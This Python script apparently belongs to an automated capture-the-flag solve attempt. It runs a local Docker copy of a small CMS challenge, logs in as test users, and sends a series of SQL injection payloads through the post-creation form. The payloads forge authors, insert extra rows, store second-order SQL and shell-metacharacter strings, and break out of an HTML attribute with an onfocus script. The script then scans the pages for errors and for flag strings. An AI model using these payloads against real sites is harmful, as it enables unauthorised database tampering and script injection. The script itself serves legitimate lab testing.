#!/usr/bin/env python3
from __future__ import annotations

import contextlib
import hashlib
import http.cookiejar
import json
import os
import shutil
import signal
import socket
import sqlite3
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "stored_state_boundary_probe"
RUNTIME = OUT / "runtime"
SRC_RUNTIME = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex03-init:latest")
DOCKER_HOST = os.environ.get("DOCKER_HOST") or f"unix://{Path.home()}/.colima/default/docker.sock"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):  # type: ignore[override]
        return None


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env["DOCKER_HOST"] = DOCKER_HOST
    return env


def free_port() -> int:
    with contextlib.closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def sha256_hex(value: str) -> str:
    return hashlib.sha256(value.encode()).hexdigest()


def reset_runtime() -> None:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run", "pkg-cache"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        dst = RUNTIME / rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(SRC_RUNTIME / rel, dst)
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    try:
        db.execute("update users set password_hash=? where username='reader'", (sha256_hex("readerpw"),))
        db.execute("update users set password_hash=? where username='whale'", (sha256_hex("whalepw"),))
        db.commit()
    finally:
        db.close()


def start_stack(port: int) -> tuple[str, subprocess.Popen[bytes]]:
    OUT.mkdir(parents=True, exist_ok=True)
    name = f"whcms-codex10-state-{os.getpid()}"
    sh = """
set -euo pipefail
chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms /tmp/pkg-cache
gosu whcms /app/bin/whcms-signer &
SIGNER_PID=$!
trap 'kill "$SIGNER_PID" 2>/dev/null || true' EXIT
gosu whcms /app/bin/whcms-web
"""
    cmd = [
        "docker",
        "run",
        "--rm",
        "--name",
        name,
        "--platform",
        "linux/amd64",
        "-p",
        f"127.0.0.1:{port}:3000",
        "-e",
        "PKG_NATIVE_CACHE_PATH=/tmp/pkg-cache",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "-v",
        f"{RUNTIME / 'pkg-cache'}:/tmp/pkg-cache",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        sh,
    ]
    proc = subprocess.Popen(
        cmd,
        stdout=(OUT / "docker.stdout").open("wb"),
        stderr=(OUT / "docker.stderr").open("wb"),
        env=docker_env(),
    )
    return name, proc


def fetch(
    opener: urllib.request.OpenerDirector,
    base: str,
    path: str,
    *,
    method: str = "GET",
    data: dict[str, str] | None = None,
) -> dict:
    body = None
    headers = {}
    if data is not None:
        body = urllib.parse.urlencode(data, doseq=True).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        method = "POST"
    req = urllib.request.Request(base + path, data=body, headers=headers, method=method)
    try:
        resp = opener.open(req, timeout=6)
    except urllib.error.HTTPError as err:
        resp = err
    raw = resp.read()
    text = raw.decode("utf-8", "replace")
    return {
        "path": path,
        "status": getattr(resp, "code", None),
        "location": resp.headers.get("Location"),
        "content_type": resp.headers.get("Content-Type"),
        "set_cookie": resp.headers.get("Set-Cookie"),
        "body": text,
    }


def wait_ready(proc: subprocess.Popen[bytes], port: int) -> None:
    base = f"http://127.0.0.1:{port}"
    opener = urllib.request.build_opener(NoRedirect)
    last = None
    deadline = time.time() + 35
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"stack exited early rc={proc.returncode}")
        try:
            if fetch(opener, base, "/")["status"] == 200:
                return
        except Exception as exc:
            last = repr(exc)
        time.sleep(0.25)
    raise RuntimeError(f"stack not ready: {last}")


def db_rows(nonce: str) -> list[dict]:
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    try:
        cols = ["id", "title", "body", "public", "author", "created_at"]
        return [
            dict(zip(cols, row))
            for row in db.execute(
                """
                select id,title,body,public,author,created_at
                from posts
                where title like ? or body like ? or author like ? or created_at like ?
                order by id
                """,
                (f"%{nonce}%", f"%{nonce}%", f"%{nonce}%", f"%{nonce}%"),
            ).fetchall()
        ]
    finally:
        db.close()


def compact_page(page: dict, nonce: str) -> dict:
    text = page["body"]
    needles = [
        nonce,
        "SQLITE",
        "Server error",
        "TypeError",
        "ReferenceError",
        "SyntaxError",
        "not allowed",
        "FAKE_SQL",
        "readflag",
        "sign-token",
        "NHNC{",
    ]
    pos = min([p for p in (text.find(n) for n in needles) if p >= 0] or [-1])
    snippet = ""
    if pos >= 0:
        snippet = text[max(0, pos - 220) : pos + 520]
    return {
        "status": page["status"],
        "location": page["location"],
        "has_nonce": nonce in text,
        "has_server_error": "Server error" in text or page["status"] == 500,
        "has_sqlite_error": "SQLITE" in text.upper(),
        "raw_quote_marker": f"\"{nonce}" in text or f"'{nonce}" in text,
        "raw_shell_marker": f";printf {nonce}" in text,
        "flag_like": "NHNC{" in text,
        "snippet": snippet,
    }


def login(base: str, username: str, password: str) -> tuple[urllib.request.OpenerDirector, dict]:
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar), NoRedirect)
    resp = fetch(
        opener,
        base,
        f"/login?{urllib.parse.urlencode({'username': username, 'password': password})}",
    )
    return opener, {k: resp[k] for k in resp if k != "body"}


def inject_case(opener: urllib.request.OpenerDirector, base: str, title_payload: str, body: str) -> dict:
    data = {
        "title": title_payload,
        "text": body,
        "body": body,
        "public": "1",
    }
    resp = fetch(opener, base, "/dashboard/posts", data=data)
    return {
        "status": resp["status"],
        "location": resp["location"],
        "content_type": resp["content_type"],
        "body_head": resp["body"][:400],
    }


def main() -> int:
    nonce = os.environ.get("WHCMS_STATE_NONCE") or f"state{int(time.time())}"
    reset_runtime()
    port = free_port()
    name, proc = start_stack(port)
    base = f"http://127.0.0.1:{port}"
    report: dict = {"nonce": nonce, "cases": [], "pages": {}, "logs": {}}
    try:
        wait_ready(proc, port)
        reader, reader_login = login(base, "reader", "readerpw")
        whale, whale_login = login(base, "whale", "whalepw")
        report["reader_login"] = reader_login
        report["whale_login"] = whale_login

        cases = [
            {
                "label": "baseline_public_whale_author",
                "payload": f"x','B_{nonce}_base',1,'whale','D_{nonce}_base')--",
                "body": f"unused-{nonce}-base",
            },
            {
                "label": "multirow_extra_public_whale",
                "payload": f"x','B_{nonce}_m1',1,'reader','D_{nonce}_m1'),('T_{nonce}_m2','B_{nonce}_m2',1,'whale','D_{nonce}_m2')--",
                "body": f"unused-{nonce}-multi",
            },
            {
                "label": "author_second_order_sql_text",
                "payload": f"x','B_{nonce}_author_sql',1,'A_{nonce}'' OR 1=1 --','D_{nonce}_author_sql')--",
                "body": f"unused-{nonce}-author-sql",
            },
            {
                "label": "author_shellish_text",
                "payload": f"x','B_{nonce}_author_shell',1,'A_{nonce};printf {nonce}>&4;.png','D_{nonce}_author_shell')--",
                "body": f"unused-{nonce}-author-shell",
            },
            {
                "label": "created_at_attribute_breakout",
                "payload": f"x','B_{nonce}_date_attr',1,'whale','D_{nonce}_date\" autofocus onfocus=alert(1) x=\"')--",
                "body": f"unused-{nonce}-date-attr",
            },
            {
                "label": "private_reader_dashboard_state",
                "payload": f"x','B_{nonce}_reader_private',0,'reader','D_{nonce}_reader_private')--",
                "body": f"unused-{nonce}-reader-private",
            },
            {
                "label": "title_second_row_quote_sql",
                "payload": f"x','B_{nonce}_t1',1,'reader','D_{nonce}_t1'),('T_{nonce}'' UNION SELECT 1 --','B_{nonce}_title_sql',1,'whale','D_{nonce}_title_sql')--",
                "body": f"unused-{nonce}-title-sql",
            },
            {
                "label": "returning_expression_boundary",
                "payload": f"x','B_{nonce}_returning',1,'whale','D_{nonce}_returning') returning body--",
                "body": f"unused-{nonce}-returning",
            },
        ]

        for case in cases:
            before = db_rows(nonce)
            response = inject_case(reader, base, case["payload"], case["body"])
            after = db_rows(nonce)
            new_rows = [row for row in after if row not in before]
            case_report = {
                "label": case["label"],
                "payload": case["payload"],
                "payload_len": len(case["payload"]),
                "response": response,
                "new_rows": new_rows,
            }
            report["cases"].append(case_report)

        rows = db_rows(nonce)
        report["all_rows"] = rows
        anon = urllib.request.build_opener(NoRedirect)
        targets: list[tuple[str, urllib.request.OpenerDirector, str]] = [
            ("anon_index", anon, "/"),
            ("reader_dashboard", reader, "/dashboard"),
            ("whale_dashboard", whale, "/dashboard"),
        ]
        for row in rows:
            targets.append((f"anon_post_{row['id']}", anon, f"/post/{row['id']}"))
        for label, opener, path in targets:
            page = fetch(opener, base, path)
            report["pages"][label] = compact_page(page, nonce)

    finally:
        subprocess.run(["docker", "rm", "-f", name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, env=docker_env())
        if proc.poll() is None:
            proc.send_signal(signal.SIGTERM)
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                proc.send_signal(signal.SIGKILL)
                proc.wait(timeout=3)

    for log_name in ["docker.stdout", "docker.stderr"]:
        path = OUT / log_name
        text = path.read_text(errors="replace") if path.exists() else ""
        report["logs"][log_name] = {
            "len": len(text),
            "has_nonce": nonce in text,
            "has_sqlite_error": "SQLITE" in text.upper(),
            "has_server_error": "Server error" in text,
            "has_flag_like": "NHNC{" in text,
            "tail": text[-4000:],
        }

    summary = {
        "nonce": nonce,
        "inserted_rows": len(report.get("all_rows", [])),
        "case_statuses": {case["label"]: case["response"]["status"] for case in report["cases"]},
        "case_new_row_counts": {case["label"]: len(case["new_rows"]) for case in report["cases"]},
        "controlled_public_authors": sorted({row["author"] for row in report.get("all_rows", []) if row["public"] == 1}),
        "page_server_errors": [label for label, page in report["pages"].items() if page["has_server_error"]],
        "page_sqlite_errors": [label for label, page in report["pages"].items() if page["has_sqlite_error"]],
        "page_nonce_reflections": [label for label, page in report["pages"].items() if page["has_nonce"]],
        "flag_like_pages": [label for label, page in report["pages"].items() if page["flag_like"]],
        "log_sqlite_error": any(v["has_sqlite_error"] for v in report["logs"].values()),
        "log_flag_like": any(v["has_flag_like"] for v in report["logs"].values()),
    }
    (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
